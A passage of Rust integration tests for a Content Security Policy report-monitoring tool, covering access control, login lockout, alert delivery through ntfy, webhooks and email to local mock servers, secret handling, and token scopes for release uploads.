            scope(json!({"and": []})),
        )
        .await;
        assert!(
            csv.head.contains("text/csv") && csv.body.lines().count() == 5,
            "{}",
            csv.body
        );
        let new_vals = api(
            addr,
            "POST",
            "/api/query/new",
            &viewer_c,
            scope(json!({"and": []})),
        )
        .await
        .json();
        assert!(
            new_vals
                .as_array()
                .unwrap()
                .iter()
                .any(|v| v["value"] == "evil.example.net")
        );
        let bad = api(
            addr,
            "POST",
            "/api/query/kpis",
            &viewer_c,
            scope(json!({"field": "password_hash", "op": "eq", "value": "x"})),
        )
        .await;
        assert_eq!(bad.status, 400);

        // --- issues and views
        let issues = api(
            addr,
            "POST",
            "/api/issues",
            &viewer_c,
            json!({ "project": project }),
        )
        .await
        .json();
        let first = issues["items"][0]["id"].as_i64().unwrap();
        assert_eq!(issues["items"][0]["reporters"], 1);
        assert_eq!(
            api(
                addr,
                "PATCH",
                &format!("/api/issues/{first}"),
                &viewer_c,
                json!({ "status": "archived" })
            )
            .await
            .status,
            403
        );
        assert_eq!(
            api(
                addr,
                "PATCH",
                &format!("/api/issues/{first}"),
                &fresh_c,
                json!({ "status": "investigating" })
            )
            .await
            .status,
            204
        );
        assert_eq!(
            api(
                addr,
                "POST",
                &format!("/api/issues/{first}/comments"),
                &fresh_c,
                json!({ "body": "Prüfe ich" })
            )
            .await
            .status,
            201
        );
        let d = api(
            addr,
            "GET",
            &format!("/api/issues/{first}"),
            &viewer_c,
            Value::Null,
        )
        .await
        .json();
        assert_eq!(d["issue"]["status"], "investigating");
        assert_eq!(d["comments"][0]["body"], "Prüfe ich");
        assert!(!d["samples"].as_array().unwrap().is_empty());
        let v = api(addr, "POST", "/api/views", &fresh_c, json!({ "name": "Skimmer", "project_id": project, "definition": { "filter": no_noise }, "shared": true })).await.json();
        let view = v["id"].as_i64().unwrap();
        assert_eq!(
            api(
                addr,
                "POST",
                &format!("/api/views/{view}/favorite"),
                &viewer_c,
                Value::Null
            )
            .await
            .status,
            204
        );
        let views = api(addr, "GET", "/api/views", &viewer_c, Value::Null)
            .await
            .json();
        assert!(
            views
                .as_array()
                .unwrap()
                .iter()
                .any(|x| x["id"] == view && x["favorite"] == true)
        );
        // Only the owner (or an admin) changes a view; names are checked.
        let vpath = format!("/api/views/{view}");
        let rename = |name: &str| json!({ "name": name });
        assert_eq!(
            api(addr, "PATCH", &vpath, &viewer_c, rename("Mine now"))
                .await
                .status,
            403
        );
        assert_eq!(
            api(addr, "PATCH", &vpath, &fresh_c, rename("  "))
                .await
                .status,
            400
        );
        assert_eq!(
            api(addr, "PATCH", &vpath, &fresh_c, rename("Skimmer 2"))
                .await
                .status,
            204
        );
        assert_eq!(
            api(
                addr,
                "DELETE",
                &format!("{vpath}/favorite"),
                &viewer_c,
                Value::Null
            )
            .await
            .status,
            204
        );
        let views = api(addr, "GET", "/api/views", &viewer_c, Value::Null)
            .await
            .json();
        let listed = views
            .as_array()
            .unwrap()
            .iter()
            .find(|x| x["id"] == view)
            .unwrap();
        assert_eq!(listed["name"], "Skimmer 2");
        assert_eq!(listed["favorite"], false);
        assert_eq!(
            api(addr, "DELETE", &vpath, &viewer_c, Value::Null)
                .await
                .status,
            403
        );
        assert_eq!(
            api(addr, "DELETE", &vpath, &fresh_c, Value::Null)
                .await
                .status,
            204
        );
        assert_eq!(
            api(addr, "DELETE", &vpath, &fresh_c, Value::Null)
                .await
                .status,
            404
        );

        // --- admin
        let settings = api(addr, "PUT", "/api/settings", &admin_c, json!({ "retention_raw_days": 30, "retention_hourly_days": 395, "noise_hosts": ["*.ads.example"] })).await;
        assert_eq!(settings.status, 200, "{}", settings.body);
        let audit = api(addr, "GET", "/api/audit", &admin_c, Value::Null)
            .await
            .json();
        assert!(
            audit
                .as_array()
                .unwrap()
                .iter()
                .any(|a| a["action"] == "settings.update")
        );
        jobs::retention(&db, &blobs).await.unwrap();

        // --- logout ends the session; brute force locks the account
        let out = api(addr, "POST", "/api/auth/logout", &viewer_c, Value::Null).await;
        assert_eq!(out.status, 204);
        assert!(
            out.head.contains("__Host-Http-session=; Path=/;") && out.head.contains("Max-Age=0"),
            "logout deletes the cookie: {}",
            out.head
        );
        assert_eq!(
            api(addr, "GET", "/api/auth/me", &viewer_c, Value::Null)
                .await
                .status,
            401
        );
        let mut last = 0;
        for _ in 0..6 {
            last = login(addr, &viewer, "wrong-password").await.status;
        }
        assert_eq!(last, 429);
        assert_eq!(
            login(addr, &viewer, &viewer_pw).await.status,
            429,
            "locked even with the right password"
        );

        writer.abort();
        for id in [project, created_id] {
            sqlx::query("DELETE FROM projects WHERE id = $1")
                .bind(id)
                .execute(&db)
                .await
                .unwrap();
        }
        sqlx::query("DELETE FROM settings WHERE key = 'app'")
            .execute(&db)
            .await
            .unwrap();
    }

    /// An HTTP target that records every request and answers with the next status from
    /// `statuses`, then 200.
    async fn mock_target(
        statuses: Vec<u16>,
    ) -> (String, std::sync::Arc<std::sync::Mutex<Vec<String>>>) {
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let url = format!("http://{}", listener.local_addr().unwrap());
        let seen = std::sync::Arc::new(std::sync::Mutex::new(vec![]));
        let log = seen.clone();
        let statuses = std::sync::Mutex::new(std::collections::VecDeque::from(statuses));
        tokio::spawn(async move {
            loop {
                let (mut s, _) = listener.accept().await.unwrap();
                let mut buf = vec![];
                let mut chunk = [0u8; 4096];
                loop {
                    let n = s.read(&mut chunk).await.unwrap();
                    buf.extend_from_slice(&chunk[..n]);
                    let Some(end) = buf.windows(4).position(|w| w == b"\r\n\r\n") else {
                        if n == 0 {
                            break;
                        }
                        continue;
                    };
                    let head = String::from_utf8_lossy(&buf[..end]).to_ascii_lowercase();
                    let len: usize = head
                        .lines()
                        .find_map(|l| l.strip_prefix("content-length:"))
                        .and_then(|v| v.trim().parse().ok())
                        .unwrap_or(0);
                    if n == 0 || buf.len() >= end + 4 + len {
                        break;
                    }
                }
                log.lock()
                    .unwrap()
                    .push(String::from_utf8_lossy(&buf).into_owned());
                let status = statuses.lock().unwrap().pop_front().unwrap_or(200);
                let answer = format!(
                    "HTTP/1.1 {status} X\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                );
                let _ = s.write_all(answer.as_bytes()).await;
            }
        });
        (url, seen)
    }

    async fn scalar(db: &PgPool, sql: &'static str, id: i64) -> i64 {
        sqlx::query_scalar(sql)
            .bind(id)
            .fetch_one(db)
            .await
            .unwrap()
    }

    /// Integrations and rules through the API, then ingest -> outbox -> dispatcher -> HTTP target.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn alerts_end_to_end() {
        let (db, valkey) = deps().await;
        let _: () = redis::cmd("DEL")
            .arg("login:fail:ip:127.0.0.1")
            .arg("login:lock:ip:127.0.0.1")
            .query_async(&mut valkey.clone())
            .await
            .unwrap();
        let (project, key) = new_project(&db).await;
        let (other, _) = new_project(&db).await;
        let (st, rx) = state(db.clone(), valkey.clone());
        let cfg = st.alerts.clone();
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let cookie = |r: Resp| r.cookie();
        let (admin, pw) = new_user(&db, "admin", false).await;
        let admin = cookie(login(addr, &admin, &pw).await);
        let (analyst, pw) = new_user(&db, "analyst", false).await;
        let analyst = cookie(login(addr, &analyst, &pw).await);
        let (viewer, pw) = new_user(&db, "viewer", false).await;
        let viewer = cookie(login(addr, &viewer, &pw).await);
        let (ntfy_url, ntfy) = mock_target(vec![]).await;
        let (hook_url, hook) = mock_target(vec![500, 400]).await;
        let tag = ingest::random_token(8);

        // --- integrations: admin only, secrets write-only
        let ntfy_body = json!({ "name": format!("ntfy-{tag}"), "kind": "ntfy",
            "config": { "server": ntfy_url, "topic": "csp", "auth": "token" },
            "secrets": { "token": "tk_secret_123" } });
        assert_eq!(
            api(
                addr,
                "POST",
                "/api/integrations",
                &analyst,
                ntfy_body.clone()
            )
            .await
            .status,
            403
        );
        let r = api(addr, "POST", "/api/integrations", &admin, ntfy_body).await;
        assert_eq!(r.status, 200, "{}", r.body);
        let ntfy_id = r.json()["id"].as_i64().unwrap();
        let r = api(
            addr,
            "POST",
            "/api/integrations",
            &admin,
            json!({ "name": format!("hook-{tag}"),
            "kind": "webhook", "config": { "url": hook_url }, "project_ids": [other] }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let hook_id = r.json()["id"].as_i64().unwrap();
        let signing = r.json()["signing_secret"].as_str().unwrap().to_owned();
        assert!(signing.starts_with("whsec_"));
        let list = api(addr, "GET", "/api/integrations", &admin, Value::Null).await;
        assert!(
            !list.body.contains("tk_secret_123") && !list.body.contains(&signing),
            "{}",
            list.body
        );
        let list = api(
            addr,
            "GET",
            &format!("/api/integrations?project={project}"),
            &viewer,
            Value::Null,
        )
        .await;
        let items = list.json();
        let mine = items
            .as_array()
            .unwrap()
            .iter()
            .find(|i| i["id"] == ntfy_id)
            .unwrap();
        assert!(mine["config"].is_null(), "no config for viewers");
        assert!(
            !items.as_array().unwrap().iter().any(|i| i["id"] == hook_id),
            "the webhook is only for the other project"
        );
        let stored: Vec<u8> = sqlx::query_scalar("SELECT secret FROM integrations WHERE id = $1")
            .bind(ntfy_id)
            .fetch_one(&db)
            .await
            .unwrap();
        assert!(
            !stored.windows(13).any(|w| w == b"tk_secret_123"),
            "sealed at rest"
        );

        let r = api(
            addr,
            "POST",
            &format!("/api/integrations/{ntfy_id}/test"),
            &admin,
            Value::Null,
        )
        .await;
        assert_eq!(r.json()["ok"], true, "{}", r.body);
        {
            let seen = ntfy.lock().unwrap();
            assert_eq!(seen.len(), 1);
            let req = seen[0].to_ascii_lowercase();
            assert!(req.contains("authorization: bearer tk_secret_123"), "{req}");
            assert!(req.contains("csp scout test notification"), "{req}");
        }

        // --- rules: analyst and up, checked against the project and the trigger
        let rule = |trigger: &str, targets: Value| {
            json!({ "project_id": project, "name": format!("r-{trigger}"), "trigger": trigger,
                    "severity": "critical", "threshold": 1, "window_minutes": 5, "targets": targets })
        };
        assert_eq!(
            api(
                addr,
                "POST",
                "/api/alerts",
                &viewer,
                rule("issue.new", json!([ntfy_id]))
            )
            .await
            .status,
            403
        );
        let r = api(
            addr,
            "POST",
            "/api/alerts",
            &analyst,
            rule("issue.new", json!([ntfy_id, hook_id])),
        )
        .await;
        assert_eq!(
            r.status, 400,
            "webhook not allowed for this project: {}",
            r.body
        );
        let mut bad = rule("issue.new", json!([ntfy_id]));
        bad["filter"] = json!({ "and": [{ "field": "document_path", "op": "eq", "value": "/" }] });
        assert_eq!(
            api(addr, "POST", "/api/alerts", &analyst, bad).await.status,
            400
        );
        let r = api(
            addr,
            "POST",
            "/api/alerts",
            &analyst,
            rule("issue.new", json!([ntfy_id])),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let issue_rule = r.json()["id"].as_i64().unwrap();
        let r = api(
            addr,
            "POST",
            "/api/alerts",
            &analyst,
            rule("threshold", json!([ntfy_id])),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let threshold_rule = r.json()["id"].as_i64().unwrap();
        let rules = api(
            addr,
            "GET",
            &format!("/api/alerts?project={project}"),
            &viewer,
            Value::Null,
        )
        .await;
        assert_eq!(rules.json().as_array().unwrap().len(), 2, "{}", rules.body);
        assert_eq!(rules.json()[0]["targets"], json!([ntfy_id]));

        // --- ingest: one new issue (and host) in the outbox, then one message per rule
        let path = format!("/r/{key}");
        let host_fixture = include_bytes!("../tests/fixtures/chrome-legacy-host.json");
        for _ in 0..2 {
            assert_eq!(
                send(addr, "POST", &path, &[], host_fixture).await.status,
                204
            );
        }
        assert_eq!(
            wait_for(
                &db,
                "SELECT count(*) FROM reports WHERE project_id = $1",
                project,
                2
            )
            .await,
            2
        );
        let events =
            "SELECT count(*) FROM alert_events WHERE project_id = $1 AND kind = 'issue.new'";
        assert_eq!(scalar(&db, events, project).await, 1);
        let hosts = "SELECT count(*) FROM alert_events WHERE project_id = $1 AND kind = 'host.new'";
        assert_eq!(scalar(&db, hosts, project).await, 1);

        alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now())
            .await
            .unwrap();
        assert_eq!(
            scalar(
                &db,
                "SELECT count(*) FROM alert_events WHERE project_id = $1",
                project
            )
            .await,
            0
        );
        let sent = "SELECT count(*) FROM alert_deliveries WHERE rule_id = $1 AND status = 'sent'";
        assert_eq!(scalar(&db, sent, issue_rule).await, 1);
        assert_eq!(scalar(&db, sent, threshold_rule).await, 1);
        {
            let seen = ntfy.lock().unwrap();
            assert_eq!(seen.len(), 3, "test + new issue + threshold firing");
            let issue = seen
                .iter()
                .find(|r| r.contains("New issue"))
                .expect("issue message");
            assert!(
                issue.contains("evil.example.net") && issue.contains(r#""priority":5"#),
                "{issue}"
            );
            assert!(issue.contains("https://scout.test/issues/"), "{issue}");
            for leak in ["checkout", "s3cret", "skimmer.js", "coupon"] {
                assert!(!issue.contains(leak), "{leak} leaked: {issue}");
            }
            assert!(seen.iter().any(|r| r.contains("Firing: r-threshold")));
        }

        // Still above the threshold: silent. Ten minutes later the window is empty: resolved.
        alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now())
            .await
            .unwrap();
        assert_eq!(ntfy.lock().unwrap().len(), 3);
        let later = chrono::Utc::now() + chrono::TimeDelta::minutes(10);
        alerts::dispatch::run_once(&db, &cfg, later).await.unwrap();
        assert_eq!(ntfy.lock().unwrap().len(), 4);
        assert!(ntfy.lock().unwrap()[3].contains("Resolved: r-threshold"));
        let r = api(
            addr,
            "DELETE",
            &format!("/api/alerts/{threshold_rule}"),
            &analyst,
            Value::Null,
        )
        .await;
        assert_eq!(r.status, 204);

        // Two dispatchers at once (two instances): still one message.
        let fixture = include_bytes!("../tests/fixtures/firefox-legacy.json");
        assert_eq!(send(addr, "POST", &path, &[], fixture).await.status, 204);
        assert_eq!(wait_for(&db, events, project, 1).await, 1);
        let (a, b) = tokio::join!(
            alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now()),
            alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now())
        );
        a.unwrap();
        b.unwrap();
        // The tick that lost the lock may leave the delivery for the next one.
        alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now())
            .await
            .unwrap();
        assert_eq!(ntfy.lock().unwrap().len(), 5);

        // --- the webhook: signed, retried on 500, failed on 400
        let r = api(
            addr,
            "PATCH",
            &format!("/api/integrations/{hook_id}"),
            &admin,
            json!({ "project_ids": [] }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let r = api(
            addr,
            "PATCH",
            &format!("/api/alerts/{issue_rule}"),
            &analyst,
            json!({ "targets": [ntfy_id, hook_id] }),
        )
        .await;
        assert_eq!(r.status, 204, "{}", r.body);
        let fixture = include_bytes!("../tests/fixtures/safari-legacy.json");
        assert_eq!(send(addr, "POST", &path, &[], fixture).await.status, 204);
        assert_eq!(wait_for(&db, events, project, 1).await, 1);
        alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now())
            .await
            .unwrap();
        let delivery: (i64, String, i32) = sqlx::query_as(
            "SELECT id, status, attempts FROM alert_deliveries WHERE integration_id = $1",
        )
        .bind(hook_id)
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(
            (delivery.1.as_str(), delivery.2),
            ("pending", 1),
            "500: retry later"
        );
        {
            let seen = hook.lock().unwrap();
            let req = &seen[0];
            let (head, body) = req.split_once("\r\n\r\n").unwrap();
            let header = |name: &str| {
                head.lines()
                    .find_map(|l| {
                        l.split_once(':')
                            .filter(|(k, _)| k.eq_ignore_ascii_case(name))
                    })
                    .map(|(_, v)| v.trim().to_owned())
                    .unwrap()
            };
            let id = header("webhook-id");
            assert_eq!(id, format!("msg_{}", delivery.0));
            let ts: i64 = header("webhook-timestamp").parse().unwrap();
            assert_eq!(
                header("webhook-signature"),
                alerts::send::sign(&signing, &id, ts, body).unwrap()
            );
            let payload: Value = serde_json::from_str(body).unwrap();
            assert_eq!(payload["version"], 1);
            assert_eq!(payload["trigger"], "issue.new");
        }
        sqlx::query("UPDATE alert_deliveries SET next_attempt_at = now() WHERE id = $1")
            .bind(delivery.0)
            .execute(&db)
            .await
            .unwrap();
        alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now())
            .await
            .unwrap();
        let status: String =
            sqlx::query_scalar("SELECT status FROM alert_deliveries WHERE id = $1")
                .bind(delivery.0)
                .fetch_one(&db)
                .await
                .unwrap();
        assert_eq!(status, "failed", "400: no retry");
        let r = api(
            addr,
            "GET",
            &format!("/api/alerts/{issue_rule}/deliveries"),
            &viewer,
            Value::Null,
        )
        .await;
        assert!(
            r.json()
                .as_array()
                .unwrap()
                .iter()
                .all(|d| d["error"].is_null()),
            "{}",
            r.body
        );
        let r = api(addr, "GET", "/api/integrations", &admin, Value::Null).await;
        let h = r
            .json()
            .as_array()
            .unwrap()
            .iter()
            .find(|i| i["id"] == hook_id)
            .cloned()
            .unwrap();
        assert!(
            h["last_error"].as_str().unwrap().contains("HTTP 400"),
            "{h}"
        );

        let audit: i64 = sqlx::query_scalar(
            "SELECT count(*) FROM audit_log WHERE details::text LIKE '%tk_secret_123%' OR details::text LIKE '%whsec_%'",
        )
        .fetch_one(&db)
        .await
        .unwrap();
        assert_eq!(audit, 0, "no secret in the audit log");
        for p in [project, other] {
            sqlx::query("DELETE FROM projects WHERE id = $1")
                .bind(p)
                .execute(&db)
                .await
                .unwrap();
        }
        sqlx::query("DELETE FROM integrations WHERE id IN ($1, $2)")
            .bind(ntfy_id)
            .bind(hook_id)
            .execute(&db)
            .await
            .unwrap();
        writer.abort();
    }

    /// An SMTP server that accepts every mail and records each session (commands and data).
    async fn mock_smtp() -> (u16, std::sync::Arc<std::sync::Mutex<Vec<String>>>) {
        use tokio::io::AsyncBufReadExt;
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let seen = std::sync::Arc::new(std::sync::Mutex::new(vec![]));
        let log = seen.clone();
        tokio::spawn(async move {
            loop {
                let (s, _) = listener.accept().await.unwrap();
                let (r, mut w) = s.into_split();
                let mut lines = tokio::io::BufReader::new(r).lines();
                w.write_all(b"220 mock ESMTP\r\n").await.unwrap();
                let (mut session, mut data) = (String::new(), false);
                while let Ok(Some(line)) = lines.next_line().await {
                    session.push_str(&line);
                    session.push('\n');
                    let verb = line.get(..4).unwrap_or_default().to_ascii_uppercase();
                    let answer: &[u8] = match (data, verb.as_str()) {
                        (true, _) if line == "." => {
                            data = false;
                            b"250 queued\r\n"
                        }
                        (true, _) => continue,
                        (_, "DATA") => {
                            data = true;
                            b"354 go ahead\r\n"
                        }
                        (_, "QUIT") => b"221 bye\r\n",
                        _ => b"250 ok\r\n",
                    };
                    let _ = w.write_all(answer).await;
                }
                // Unfold header lines, so a subject reads as one line.
                log.lock().unwrap().push(session.replace("\n ", " "));
            }
        });
        (port, seen)
    }

    /// An email integration with a digest: the test mail goes out at once, rule alerts wait for
    /// the digest window and then go out as one mail.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn email_alerts_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, key) = new_project(&db).await;
        let (mut st, rx) = state(db.clone(), valkey.clone());
        let (port, smtp) = mock_smtp().await;
        let mut cfg = alerts::Config::new(None, Some("https://scout.test".into()), 30);
        cfg.smtp = Some(
            alerts::email::Smtp::new(
                "127.0.0.1",
                "none",
                Some(port),
                None,
                "CSP Scout <scout@example.org>".parse().unwrap(),
            )
            .unwrap(),
        );
        st.alerts = Arc::new(cfg);
        let cfg = st.alerts.clone();
        let writer = tokio::spawn(ingest::writer::run(
            rx,
            db.clone(),
            valkey,
            st.ingest.clone(),
        ));
        let addr = spawn(st).await;
        let (admin, pw) = new_user(&db, "admin", false).await;
        let admin = login(addr, &admin, &pw).await.cookie();
        let (analyst, pw) = new_user(&db, "analyst", false).await;
        let analyst = login(addr, &analyst, &pw).await.cookie();

        let tag = ingest::random_token(8);
        let r = api(
            addr,
            "POST",
            "/api/integrations",
            &admin,
            json!({ "name": format!("mail-{tag}"), "kind": "email",
                    "config": { "to": ["ops@example.org"], "digest_minutes": 5 },
                    "project_ids": [project] }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);
        let mail_id = r.json()["id"].as_i64().unwrap();
        assert!(r.json()["signing_secret"].is_null());

        let r = api(
            addr,
            "POST",
            &format!("/api/integrations/{mail_id}/test"),
            &admin,
            Value::Null,
        )
        .await;
        assert_eq!(r.json()["ok"], true, "{}", r.body);
        assert_eq!(r.json()["http_status"], 250, "SMTP reply code");
        {
            let seen = smtp.lock().unwrap();
            assert_eq!(seen.len(), 1);
            assert!(seen[0].contains("RCPT TO:<ops@example.org>"), "{}", seen[0]);
            assert!(
                seen[0].contains("Subject: CSP Scout test notification"),
                "{}",
                seen[0]
            );
        }

        let r = api(
            addr,
            "POST",
            "/api/alerts",
            &analyst,
            json!({ "project_id": project, "name": "r-email", "trigger": "issue.new",
                    "severity": "warning", "targets": [mail_id] }),
        )
        .await;
        assert_eq!(r.status, 200, "{}", r.body);

        let host_fixture = include_bytes!("../tests/fixtures/chrome-legacy-host.json");
        let path = format!("/r/{key}");
        assert_eq!(
            send(addr, "POST", &path, &[], host_fixture).await.status,
            204
        );
        wait_for(
            &db,
            "SELECT count(*) FROM alert_events WHERE project_id = $1 AND kind = 'issue.new'",
            project,
            1,
        )
        .await;
        dispatch_all(&db, &cfg, project).await;
        let digest = "SELECT count(*) FROM alert_deliveries
                      WHERE integration_id = $1 AND kind = 'digest' AND status = 'pending'";
        assert_eq!(scalar(&db, digest, mail_id).await, 1, "collected, not sent");
        assert_eq!(smtp.lock().unwrap().len(), 1);

        // The digest window ends. Another test's dispatcher may hold the lock, or take the mail and
        // fail it because it has no SMTP server; only then is it queued again.
        let sent = "SELECT count(*) FROM alert_deliveries
                    WHERE integration_id = $1 AND kind = 'digest' AND status = 'sent'";
        for _ in 0..100 {
            sqlx::query(
                "UPDATE alert_deliveries
                 SET status = 'pending', next_attempt_at = now() - interval '1 second'
                 WHERE integration_id = $1
                   AND (attempts = 0 OR error = 'SMTP is not configured (SMTP_HOST)')",
            )
            .bind(mail_id)
            .execute(&db)
            .await
            .unwrap();
            alerts::dispatch::run_once(&db, &cfg, chrono::Utc::now())
                .await
                .unwrap();
            if scalar(&db, sent, mail_id).await == 1 {
                break;
            }
            tokio::time::sleep(Duration::from_millis(100)).await;
        }
        assert_eq!(scalar(&db, sent, mail_id).await, 1);
        {
            let seen = smtp.lock().unwrap();
            assert_eq!(seen.len(), 2);
            let mail = &seen[1];
            assert!(mail.contains("Subject: [IT] New issue:"), "{mail}");
            assert!(mail.contains("Rule: r-email"), "{mail}");
            assert!(mail.contains("https://scout.test/issues/"), "{mail}");
            for leak in ["checkout", "s3cret", "skimmer.js", "coupon"] {
                assert!(!mail.contains(leak), "{leak} leaked: {mail}");
            }
        }
        sqlx::query("DELETE FROM integrations WHERE id = $1")
            .bind(mail_id)
            .execute(&db)
            .await
            .unwrap();
        writer.abort();
    }

    #[tokio::test]
    #[ignore = "needs PostgreSQL"]
    async fn migrations_are_idempotent_and_constraints_hold() {
        let pool = tokio::time::timeout(Duration::from_secs(30), db::connect())
            .await
            .expect("DB not reachable");
        db::MIGRATOR.run(&pool).await.unwrap();
        let bad = sqlx::query(
            "INSERT INTO users (username, password_hash, role) VALUES ('x', 'h', 'superuser')",
        )
        .execute(&pool)
        .await;
        assert!(bad.is_err());
        let bad = sqlx::query(
            "INSERT INTO users (username, password_hash, role) VALUES ('Root Admin', 'h', 'admin')",
        )
        .execute(&pool)
        .await;
        assert!(bad.is_err());
        let (project, _) = new_project(&pool).await;
        let artifact = "INSERT INTO artifacts (project_id, debug_id, kind, blob_key, size) VALUES ($1, 'd', $2, 'k', 1)";
        let bad = sqlx::query(artifact)
            .bind(project)
            .bind("binary")
            .execute(&pool)
            .await;
        assert!(bad.is_err(), "unknown artifact kind");
        let ok = sqlx::query(artifact)
            .bind(project)
            .bind("source_map")
            .execute(&pool)
            .await;
        assert!(ok.is_ok(), "{ok:?}");
    }

    /// Suspect commits (#31, ADR 0033): requests as sentry-cli 2 and 4 send them, the scopes of a
    /// token, what is stored, and which commits an error issue names.
    #[tokio::test]
    #[ignore = "needs PostgreSQL and Valkey"]
    async fn suspect_commits_end_to_end() {
        let (db, valkey) = deps().await;
        let (project, _) = new_project(&db).await;
        let (other, _) = new_project(&db).await;
        let st = state(db.clone(), valkey).0;
        let blobs = st.blobs.clone();
        let addr = spawn(st).await;
        let (analyst, pw) = new_user(&db, "analyst", false).await;
        let cookie = login(addr, &analyst, &pw).await.cookie();
        let slug = async |id: i64| -> String {
            sqlx::query_scalar("SELECT slug FROM projects WHERE id = $1")
                .bind(id)
                .fetch_one(&db)
                .await
                .unwrap()
        };
        let (slug, other_slug) = (slug(project).await, slug(other).await);

        // --- scopes: old clients get uploads only, and each scope opens its own endpoints
        let token = async |scopes: Value| {
            let mut b = json!({ "name": "ci", "projects": [project] });
            if !scopes.is_null() {
                b["scopes"] = scopes;
            }
            api(addr, "POST", "/api/tokens", &cookie, b).await
        };
        assert_eq!(token(json!([])).await.status, 400);
        assert_eq!(token(json!(["config:write"])).await.status, 400);
        let secret = |r: Resp| r.json()["token"].as_str().unwrap().to_owned();
        let uploads = secret(token(Value::Null).await);
        let releases = secret(token(json!(["releases:write"])).await);
        let list = api(addr, "GET", "/api/tokens", &cookie, Value::Null).await;
        let scopes: Vec<Value> = list
            .json()
            .as_array()
            .unwrap()
            .iter()
            .filter(|t| t["projects"] == json!([project]))
            .map(|t| t["scopes"].clone())
            .collect();
        assert_eq!(
            scopes,
            [json!(["releases:write"]), json!(["uploads:write"])]
        );

        let org = "/api/0/organizations/default";
        let own = format!("/api/0/projects/default/{slug}/releases/");
        let foreign = format!("/api/0/projects/default/{other_slug}/releases/");
        let v1 = format!("{org}/releases/shop%401.0%2Fx/");
        let call = async |method: &str, path: &str, token: &str, body: Value| {
            let bearer = format!("Bearer {token}");
            let headers = [
                ("Authorization", bearer.as_str()),
                ("Content-Type", "application/json"),
            ];
            let body = if body.is_null() {
                String::new()
            } else {
                body.to_string()
            };
            send(addr, method, path, &headers, body.as_bytes()).await
        };
        let new = json!({ "version": "shop@1.0/x", "projects": [slug] });
        for (method, path, body) in [
            ("GET", format!("{org}/repos/?cursor="), Value::Null),
            ("POST", format!("{org}/releases/"), new.clone()),
            ("POST", own.clone(), new.clone()),
            ("PUT", v1.clone(), json!({ "commits": [] })),
            ("GET", v1.clone(), Value::Null),
            (
                "PUT",
                format!("{own}1.0/"),
                json!({ "dateReleased": "2026-12-22T13:55:23Z" }),
            ),
            ("GET", format!("{v1}previous-with-commits/"), Value::Null),
        ] {
            let status = async |token| call(method, &path, token, body.clone()).await.status;
            assert!(
                matches!(status(&releases).await, 200 | 201),
                "{method} {path}"
            );
            assert_eq!(status(&uploads).await, 403, "no scope: {method} {path}");
            let r = send(addr, method, &path, &[("Cookie", &cookie)], b"").await;
            assert_eq!(r.status, 401, "a session is no token: {method} {path}");
        }
        let chunks = format!("{org}/chunk-upload/");
        assert_eq!(
            call("GET", &chunks, &uploads, Value::Null).await.status,
            200
        );
        assert_eq!(
            call("GET", &chunks, &releases, Value::Null).await.status,
            403
        );
        let to_other = json!({ "version": "1", "projects": [other_slug] });
        let r = call("POST", &format!("{org}/releases/"), &releases, to_other).await;
        assert_eq!(r.status, 403);
        let r = call(
            "PUT",
            &format!("{foreign}1/"),
            &releases,
            json!({ "commits": [] }),
        )
        .await;
        assert_eq!(r.status, 403, "another project");

        // --- commits of two releases; the second sends the older ones again
        let commit = |sha: &str, day: u32, file: &str| {
            json!({ "id": sha.repeat(40), "message": format!("Change {sha}\n\nbody"),
                    "author_name": "Anna Test", "author_email": "anna@example.invalid",
                    "timestamp": format!("2026-12-{day:02}T14:54:28+01:00"),
                    "patch_set": [{ "path": file, "type": "M" }, { "path": "README.md", "type": "M" }] })
        };
        let previous = async |version: &str| {
            let path = format!("{org}/releases/{version}/previous-with-commits/");
            call("GET", &path, &releases, Value::Null).await.json()
        };
        assert_eq!(previous("shop%401.0%2Fx").await, json!({}));
        let first = json!({ "commits": [commit("b", 2, "shop/src/cart.js"), commit("a", 1, "shop/src/cart.js")] });
        let r = call("PUT", &v1, &releases, first.clone()).await;
        assert_eq!(
            (r.status, &r.json()["commitCount"]),
            (200, &json!(2)),
            "{}",
            r.body
        );
        assert_eq!(previous("2.0").await["lastCommit"]["id"], "b".repeat(40));
        let second = json!({ "commits": [
            commit("d", 4, "shop/src/cart.js"), commit("c", 3, "shop/src/other.js"),
            commit("b", 2, "shop/src/cart.js"), commit("a", 1, "shop/src/cart.js"),
        ] });
        let v2 = format!("{org}/releases/2.0/");
        for _ in 0..2 {
            assert_eq!(
                call("PUT", &v2, &releases, second.clone()).await.status,
                200
            );
        }
        assert_eq!(
            previous("shop%401.0%2Fx").await,
            json!({}),
            "a repeated build does not start at a later release"
        );
        let bad = json!({ "commits": [{ "id": "not a hash" }] });
        assert_eq!(call("PUT", &v2, &releases, bad).await.status, 400);
        let rows: Vec<String> = sqlx::query_scalar(
            "SELECT to_jsonb(c)::text FROM release_commits c WHERE project_id = ANY($1)",
        )
        .bind(vec![project, other])
        .fetch_all(&db)
        .await
        .unwrap();
        assert_eq!(rows.len(), 6);
        for row in &rows {
            assert!(
                row.contains("Anna Test") && row.contains(&format!("\"project_id\": {project}"))
            );
            assert!(
                !row.contains("example.invalid") && !row.contains("body"),
                "{row}"
            );
        }

        // --- the issue page
        let suspects = async |ty: &str, release: &str, file: &str, in_app: bool| -> Value {
            let id: i64 = sqlx::query_scalar(
